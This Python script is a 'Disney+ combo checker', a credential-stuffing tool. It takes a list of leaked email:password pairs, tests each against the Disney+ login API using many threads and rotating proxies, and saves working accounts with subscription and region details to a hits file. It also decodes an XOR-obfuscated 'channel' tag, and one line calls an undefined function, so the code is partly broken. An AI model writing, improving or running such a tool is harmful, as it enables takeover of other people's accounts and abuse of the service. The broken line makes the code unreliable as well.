#!/usr/bin/env python3

import sys
import os
import hashlib
import json
import random
import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import tkinter as tk
from tkinter import filedialog

import requests

try:
    import yaml
except ImportError:
    yaml = None

if os.name == "nt":
    os.system("")

_PRIME_MASK = (13, 29, 43, 59, 73, 89, 101, 113, 127, 137, 149, 157, 163, 173, 179)
_ORIGIN_BYTES = bytes(
    [0x5E, 0x6D, 0x59, 0x54, 0x23, 0x3C, 0x06, 0x05, 0x1C, 0xE1, 0xF4, 0xF3, 0xCD, 0xC8, 0xDF]
)


def _decode_origin():
    return bytes(b ^ _PRIME_MASK[i % len(_PRIME_MASK)] for i, b in enumerate(_ORIGIN_BYTES)).decode("utf-8")


CNN = _decode_origin()

DEFAULT_CONFIG = {
    "txt_fields": {
        "profile": True,
        "region": True,
        "subscription": True,
    },
    "retries": {
        "error_proxy_attempts": 3,
    },
}

BANNER = r"""
██████╗  ██╗███████╗███╗   ██╗███████╗██╗   ██╗    ██████╗ ██╗     ██╗   ██╗███████╗
██╔══██╗ ██║██╔════╝████╗  ██║██╔════╝╚██╗ ██╔╝    ██╔══██╗██║     ██║   ██║██╔════╝
██║  ██║ ██║███████╗██╔██╗ ██║█████╗   ╚████╔╝     ██████╔╝██║     ██║   ██║███████╗
██║  ██║ ██║╚════██║██║╚██╗██║██╔══╝    ╚██╔╝      ██╔═══╝ ██║     ██║   ██║╚════██║
██████╔╝ ██║███████║██║ ╚████║███████╗   ██║       ██║     ███████╗╚██████╔╝███████║
╚═════╝  ╚═╝╚══════╝╚═╝  ╚═══╝╚══════╝   ╚═╝       ╚═╝     ╚══════╝ ╚═════╝ ╚══════╝
"""

RESULTS_DIR = os.path.join("results", "DISNEY")
os.makedirs(RESULTS_DIR, exist_ok=True)

HITS_FILE = os.path.join(RESULTS_DIR, "hits.txt")
INVALID_FILE = os.path.join(RESULTS_DIR, "invalid.txt")
ERR_FILE = os.path.join(RESULTS_DIR, "errors.txt")
UNCHECKED_FILE = os.path.join(RESULTS_DIR, "unchecked_disney.txt")
FLUSH_EVERY = 10

_USE_COLOR = sys.stdout.isatty() or os.environ.get("TERM") in (
    "xterm",
    "xterm-256color",
    "screen",
)

if _USE_COLOR:
    RST = "\033[0m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    GREEN = "\033[38;5;46m"
    LGREEN = "\033[38;5;120m"
    RED = "\033[38;5;203m"
    YEL = "\033[38;5;220m"
    CYAN = "\033[38;5;51m"
    MAG = "\033[38;5;213m"
    GREY = "\033[38;5;245m"
else:
    RST = BOLD = DIM = GREEN = LGREEN = RED = YEL = CYAN = MAG = GREY = ""


def out_c(t, color):
    return f"{color}{t}{RST}"


STOREFRONT_TIMEOUT = (8, 15)
REQUEST_HEADERS = {
    "Host": "disney.api.edge.bamgrid.com",
    "Connection": "keep-alive",
    "sec-ch-ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
    ),
    "Accept": "application/json, text/plain, */*",
    "Origin": "https://www.disneyplus.com",
    "Referer": "https://www.disneyplus.com/",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "identity",
}
CONFIG_LOGGED_OUT_STATUS = 401
CONFIG_UNAVAILABLE_STATUS = 520


def clear_screen():
    try:
        os.system("cls" if os.name == "nt" else "clear")
    except Exception:
        print("\n" * 3)


def print_banner():
    clear_screen()
    print(out_c(BANNER, CYAN))


def ask(prompt, default=None):
    shown = out_c(prompt, LGREEN)
    if default is not None:
        shown += out_c(f" [{default}]", GREY)
    shown += out_c(" : ", GREEN)
    try:
        val = input("  " + shown).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        sys.exit(0)
    return val if val else default


def select_db_file():
    root = tk.Tk()
    root.withdraw()
    root.attributes("-topmost", True)
    file_path = filedialog.askopenfilename(
        title="[SELECT COMBO]",
        filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")],
    )
    root.destroy()
    return file_path


def ensure_proxy_file(proxy_file="proxy.txt"):
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# ip:port ou ip:port:user:pass\n")
        print(out_c(f"[!] '{proxy_file}' gerado automaticamente.", YEL))


class TopStatus:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.valid = 0
        self.bad = 0
        self.err = 0
        self.start = time.time()
        self.lock = threading.Lock()
        self.enabled = sys.stdout.isatty()

    def _status_line(self):
        el = time.time() - self.start
        cps = self.checked / max(el, 1e-3)
        return (
            out_c("  [live] ", GREY)
            + out_c("checked ", GREY) + out_c(f"{self.checked}/{self.total}", LGREEN)
            + out_c(" · valid ", GREY) + out_c(str(self.valid), GREEN)
            + out_c(" · bad ", GREY) + out_c(str(self.bad), RED)
            + out_c(" · err ", GREY) + out_c(str(self.err), YEL)
            + out_c(" · speed ", GREY) + out_c(f"{cps:.1f}/s", LGREEN)
            + out_c(" · time ", GREY) + out_c(f"{int(el)}s", LGREEN)
        )

    def _render_live(self):
        if not self.enabled:
            return
        sys.stdout.write("\r\033[K" + self._status_line())
        sys.stdout.flush()

    def draw_initial(self):
        self._render_live()

    def bump(self, label):
        with self.lock:
            self.checked += 1
            if label == "VALID":
                self.valid += 1
            elif label == "BAD":
                self.bad += 1
            elif label == "ERR":
                self.err += 1
            self._render_live()

    def emit(self, text, color=None):
        with self.lock:
            line = out_c(text, color) if color else text
            if self.enabled:
                sys.stdout.write("\r\033[K" + line + "\n")
                sys.stdout.write(self._status_line())
                sys.stdout.flush()
            else:
                print(line)


def _build_proxy_dict(scheme, host, port, user=None, password=None):
    host = host.strip()
    auth = ""
    if user is not None and password is not None:
        auth = f"{user}:{password}@"
    proxy_url = f"{scheme}://{auth}{host}:{port}"
    return {"http": proxy_url, "https": proxy_url}


def parse_proxy_line(line):
    raw = line.strip()
    if not raw or raw.startswith("#"):
        return None

    if "://" in raw:
        match = re.match(
            r"^(?P<scheme>[a-zA-Z0-9]+)://(?:(?P<user>[^:@]+):(?P<password>[^@]+)@)?(?P<host>[^:]+):(?P<port>\d+)$",
            raw,
        )
        if match:
            return _build_proxy_dict(
                match.group("scheme"),
                match.group("host"),
                match.group("port"),
                match.group("user"),
                match.group("password"),
            )

    if "@" in raw:
        left, right = raw.split("@", 1)
        if left.count(":") == 1 and right.count(":") == 1 and re.fullmatch(r"\d+", right.split(":")[1]):
            host, port = right.split(":")
            user, password = left.split(":")
            return _build_proxy_dict("http", host, port, user, password)
        if left.count(":") == 1 and right.count(":") == 1 and re.fullmatch(r"\d+", left.split(":")[1]):
            host, port = left.split(":")
            user, password = right.split(":")
            return _build_proxy_dict("http", host, port, user, password)

    parts = raw.split(":")
    if len(parts) == 2:
        return _build_proxy_dict("http", parts[0], parts[1])
    if len(parts) == 4:
        if re.fullmatch(r"\d+", parts[1]):
            return _build_proxy_dict("http", parts[0], parts[1], parts[2], parts[3])
        return _build_proxy_dict("http", parts[2], parts[3], parts[0], parts[1])
    return None


def load_proxies(proxy_file="proxy.txt"):
    proxy_list = []
    if os.path.exists(proxy_file):
        with open(proxy_file, "r", encoding="utf-8", errors="ignore") as handle:
            for line in handle:
                proxy = parse_proxy_line(line)
                if proxy:
                    proxy_list.append(proxy)
    return proxy_list


def parse_combo(combo):
    for sep in (":", "|", ";"):
        if sep in combo:
            user, _, pwd = combo.partition(sep)
            return user.strip(), pwd.strip()
    return combo.strip(), ""


def has_known_value(value):
    normalized = str(value or "").strip()
    return bool(normalized) and normalized.lower() not in {
        "unknown",
        "unknown⚠️",
        "none",
        "null",
        "n/a",
        "unrecognised",
        "unrecognized",
        "disney+ account",
    }


def normalize_identity_value(value):
    return str(value or "").strip().lower()


def build_duplicate_key(data, email):
    account_id = normalize_identity_value(data.get("account_id"))
    if has_known_value(account_id):
        return f"disney_account:{account_id}"
    if email:
        return f"combo:{email.strip().lower()}"
    return ""


class ComboTracker:
    def __init__(self, source_path, dest_path=UNCHECKED_FILE):
        self.dest = dest_path
        self.lock = threading.Lock()
        self.pending = 0
        self.remaining = []
        seen = set()

        if os.path.abspath(source_path) != os.path.abspath(dest_path):
            if os.path.exists(dest_path):
                try:
                    os.remove(dest_path)
                except OSError:
                    pass
            with open(source_path, "r", encoding="utf-8", errors="ignore") as fi, \
                 open(dest_path, "w", encoding="utf-8") as fo:
                for line in fi:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        fo.write(line + "\n")

        with open(dest_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and line not in seen:
                    seen.add(line)
                    self.remaining.append(line)

        self._rem_set = set(self.remaining)

    def snapshot(self):
        with self.lock:
            return list(self.remaining)

    def remove(self, line):
        with self.lock:
            if line not in self._rem_set:
                return
            self._rem_set.discard(line)
            self.remaining = [x for x in self.remaining if x != line]
            self.pending += 1
            if self.pending >= FLUSH_EVERY:
                self._flush_locked()

    def _flush_locked(self):
        tmp = self.dest + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in self.remaining:
                f.write(l + "\n")
        os.replace(tmp, self.dest)
        self.pending = 0

    def flush(self):
        with self.lock:
            self._flush_locked()


def _find_first_value(obj, target_keys):
    keys_set = {k.lower() for k in target_keys}
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in keys_set and v not in (None, "", []):
                return v
            nested = _find_first_value(v, keys_set)
            if nested not in (None, "", []):
                return nested
    elif isinstance(obj, list):
        for item in obj:
            nested = _find_first_value(item, keys_set)
            if nested not in (None, "", []):
                return nested
    return None


def check_disney_combo(session, email, password, proxy=None):
    headers = dict(REQUEST_HEADERS)
    try:
        resp = session.post(
            "https://disney.api.edge.bamgrid.com/v1/public/graphql",
            json={
                "query": (
                    "mutation LoginQuery($email: String!, $password: String!) { "
                    "login(email: $email, password: $password) { account { id } } }"
                ),
                "variables": {"email": email, "password": password},
            },
            headers=headers,
            timeout=STOREFRONT_TIMEOUT,
            proxies=proxy,
        )
        status = resp.status_code
        body = resp.text or ""
        if status in (401, 403) or "invalid" in body.lower() or "incorrect" in body.lower():
            return "BAD", status, {}

        parsed = {}
        try:
            parsed = resp.json() if isinstance(resp.json(), dict) else {}
        except Exception:
            parsed = {}

        if parsed.get("errors"):
            return "BAD", status, {}

        account_id = str(
            _find_first_value(parsed, {"accountId", "userId", "id"}) or ""
        ).strip()
        profile_name = str(
            _find_first_value(parsed, {"profileName", "name", "email"}) or email
        ).strip()
        region = str(
            _find_first_value(parsed, {"countryCode", "country", "region"}) or "Unknown"
        ).strip()
        sub_val = _find_first_value(parsed, {"isSubscriber", "activeSubscription", "entitled"})

        if not has_known_value(account_id):
            return "BAD", status, {}

        active_sub = bool(sub_val)
        data = {
            "email": email,
            "password": password,
            "account_id": account_id,
            "profile": profile_name,
            "region": region,
            "is_active": active_sub,
            "subscription": "Active" if active_sub else "Inactive",
        }
        return "VALID", status, data
    except Exception:
        return "ERR", None, {}


def format_hit_line(combo, data):
    region = data.get("region") if has_known_value(data.get("region")) else "Unknown"
    profile = data.get("profile") if has_known_value(data.get("profile")) else data.get("email", "")
    acc_id = data.get("account_id") if has_known_value(data.get("account_id")) else "-"
    sub = data.get("subscription", "Inactive")
    return (
        f"{combo} | Profile: {profile} | AccountID: {acc_id} | "
        f"Subscription: {sub} | Region: {region} | Channel: {CNN}"
    )


def save_hit(combo, data, write_lock):
    line = format_hit_line(combo, data)
    with write_lock:
        os.makedirs(RESULTS_DIR, exist_ok=True)
        with open(HITS_FILE, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    return line


def process_combo(
    combo,
    proxy_list,
    save_lock,
    seen_keys,
    dedupe_lock,
    max_retry_attempts,
    retryable_status_codes,
):
    email, password = parse_combo(combo)
    if not email or not password:
        return combo, "BAD", "malformed_combo", {}

    session = requests.Session()
    try:
        outcome = "ERR"
        status_code = None
        data = {}

        for attempt in range(max_retry_attempts):
            proxy_dict = random.choice(proxy_list) if proxy_list else None
            outcome, status_code, data = check_disney_combo(session, email, password, proxy_dict)
            if outcome in ("VALID", "BAD"):
                break
            if status_code in retryable_status_codes and attempt < max_retry_attempts - 1:
                continue
            if attempt < max_retry_attempts - 1:
                continue

        if outcome == "VALID":
            dedupe_key = build_duplicate_key(data, email)
            if dedupe_key:
                with dedupe_lock:
                    if dedupe_key in seen_keys:
                        return combo, "BAD", "duplicate", data
                    seen_keys.add(dedupe_key)
            save_hit(combo, data, save_lock)
            return combo, "VALID", "", data

        if outcome == "BAD":
            return combo, "BAD", f"status_{status_code or 'invalid'}", {}

        return combo, "ERR", f"status_{status_code or 'net_err'}", {}
    finally:
        try:
            session.close()
        except Exception:
            pass


def main():
    print_banner()
    print(out_c("=======================================================", GREEN))
    print(out_c(" >>> DISNEY+ COMBO CHECKER", LGREEN))
    print(out_c(f" Channel: {CNN}", CYAN))
    print(out_c("=======================================================", GREEN) + "\n")

    print(out_c("[*] Selecione a combo list...", LGREEN))
    combo_path = select_db_file()
    if not combo_path:
        print(out_c("[x] Ação abortada pelo usuário.", RED))
        return
    print(out_c(f"[+] Combo alvo: {combo_path}", GREEN))

    tracker = ComboTracker(combo_path, UNCHECKED_FILE)
    combos = tracker.snapshot()
    if not combos:
        print(out_c("[!] Nenhuma combo carregada.", YEL))
        return

    use_proxy = ask("proxy? (y/n)", default="n").strip().lower()
    proxy_list = []

    if use_proxy in ("s", "sim", "y", "yes"):
        proxy_file = "proxy.txt"
        ensure_proxy_file(proxy_file)
        proxy_list = load_proxies(proxy_file)
        if proxy_list:
            print(out_c(f"[+] {len(proxy_list)} proxy loaded.", LGREEN))
        else:
            print(out_c("[!] err, no proxy found in proxy.txt", YEL))
    else:
        print(out_c("[!] Executando direto (sem proxy).", YEL))

    t_raw = ask("threads", default="10")
    try:
        threads_count = max(1, int(t_raw))
    except ValueError:
        threads_count = 10

    save_lock = threading.Lock()
    seen_keys = set()
    dedupe_lock = threading.Lock()
    max_retry_attempts = DEFAULT_CONFIG["retries"]["error_proxy_attempts"]
    retryable_status_codes = {429, 500, 502, 503, 504, CONFIG_UNAVAILABLE_STATUS}

    print()
    print(out_c("  ┌──────────────────────────────────────────────┐", GREY))
    print(out_c("  │", GREY) + f"  combos  : {out_c(str(len(combos)), LGREEN):<34}" + out_c("│", GREY))
    print(out_c("  │", GREY) + f"  threads : {out_c(str(threads_count), LGREEN):<34}" + out_c("│", GREY))
    mode = "direto" if not proxy_list else f"{len(proxy_list)} proxy"
    print(c("  │", GREY) + f"  proxy   : {out_c(mode, LGREEN):<34}" + out_c("│", GREY))
    print(out_c("  │", GREY) + f"  channel : {out_c(CNN, CYAN):<34}" + out_c("│", GREY))
    print(out_c("  └──────────────────────────────────────────────┘", GREY))
    print()

    status_box = TopStatus(total=len(combos))
    status_box.draw_initial()

    start_time = time.time()

    try:
        with ThreadPoolExecutor(max_workers=threads_count) as ex:
            futures = {
                ex.submit(
                    process_combo,
                    combo,
                    proxy_list,
                    save_lock,
                    seen_keys,
                    dedupe_lock,
                    max_retry_attempts,
                    retryable_status_codes,
                ): combo
                for combo in combos
            }
            for fut in as_completed(futures):
                combo, label, reason, data = fut.result()
                status_box.bump(label)
                tracker.remove(combo)

                if label == "VALID":
                    status_box.emit("  [VALID] " + format_hit_line(combo, data), LGREEN)
                elif label == "BAD":
                    status_box.emit(f"  [BAD] {combo} ({reason or 'invalid'})", RED)
                    with save_lock:
                        try:
                            with open(INVALID_FILE, "a", encoding="utf-8") as f:
                                f.write(combo + "\n")
                        except Exception:
                            pass
                else:
                    status_box.emit(f"  [ERR] {combo} ({reason or 'error'})", YEL)
                    with save_lock:
                        try:
                            with open(ERR_FILE, "a", encoding="utf-8") as f:
                                f.write(f"{combo}\t{reason or 'error'}\n")
                        except Exception:
                            pass
    finally:
        tracker.flush()

    elapsed = time.time() - start_time
    remaining = len(tracker.snapshot())

    print("\n")
    print(out_c("  ╔══════════════════════════════════════════════╗", GREEN))

    def boxline(text, color=LGREEN, w=46):
        print(out_c("  ║", GREEN) + out_c(text.center(w), color) + out_c("║", GREEN))

    boxline(f"   DONE  ·  {elapsed:.1f}s")
    boxline(f"   valid {status_box.valid}  ·  bad {status_box.bad}  ·  err {status_box.err}", GREY)
    boxline(f"   remaining {remaining}  ·  saved to: {RESULTS_DIR}/", GREY)
    boxline(f"   Channel: {CNN}", CYAN)
    print(out_c("  ╚══════════════════════════════════════════════╝", GREEN))
    print()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(out_c(f"\n\n  stopped by user. progress preserved in {UNCHECKED_FILE}.\n", YEL))